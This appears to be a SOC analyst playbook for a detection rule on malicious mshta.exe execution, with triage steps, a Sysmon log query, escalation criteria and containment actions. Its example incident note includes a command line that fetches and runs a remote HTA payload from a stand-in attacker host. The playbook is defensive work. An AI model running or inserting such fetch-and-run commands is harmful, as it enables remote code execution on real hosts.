# Investigation Playbook — Rule 100001 (mshta execution)

**Alert**: Possible malicious mshta execution (LOLBins abuse)
**Rule ID**: 100001
**Level**: 10
**MITRE**: T1218.005 — Signed Binary Proxy Execution: Mshta

## Initial Triage (Tier 1 SOC Analyst)

### Step 1: Validate Alert Context

- [ ] Check `data.Image` — is `mshta.exe` running from a standard path (`C:\Windows\System32\`) or an unusual path (`%TEMP%`, `%APPDATA%`, `%USERPROFILE%\Downloads`)?
- [ ] Check `data.CommandLine` — does it reference a `.hta` file, remote URL, or suspicious script?
- [ ] Check `data.User` — is this a standard user account or a service account?
- [ ] Review timestamp — does this align with legitimate access patterns?

### Step 2: Gather Evidence

```powershell
# On the Windows agent, check Sysmon operational log
Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-Sysmon/Operational'
    ID = 1
} | Where-Object { $_.Message -like '*mshta.exe*' } | Select-Object TimeCreated, Id, Message
```

### Step 3: Assess Impact

- **mshta.exe from System32 with no suspicious arguments**: Likely legitimate, low risk.
- **mshta.exe from temp/user directories**: **ESCALATE** — potential LOLBins abuse.
- **CommandLine contains remote URL (http/https)**: **ESCALATE IMMEDIATELY** — potential remote code execution.

### Step 4: Containment (if needed)

- Isolate the affected host from the network.
- Kill the mshta.exe process if active.
- Collect the `.hta` file or script for analysis.

## Escalation Criteria

Escalate to Tier 2 if ANY of the following:

- mshta.exe executing from non-system directory
- CommandLine references external URL or `.hta` from temp paths
- Multiple mshta executions in short timeframe
- Parent process is Office macro, PowerShell, or script host

## Example Incident Note

```
**Alert**: Possible malicious mshta execution (Rule 100001)
**Time**: 2026-12-12 14:30:00 EST
**Affected Host**: WIN-WS-001
**User**: jdoe
**Image**: C:\Users\jdoe\AppData\Local\Temp\mshta.exe
**CommandLine**: mshta.exe http://attacker.com/payload.hta
**Assessment**: High risk — potential remote code execution via LOLBins
**Action Taken**: Host isolated, process terminated, payload collected for analysis
**Escalation**: Yes — Tier 2
```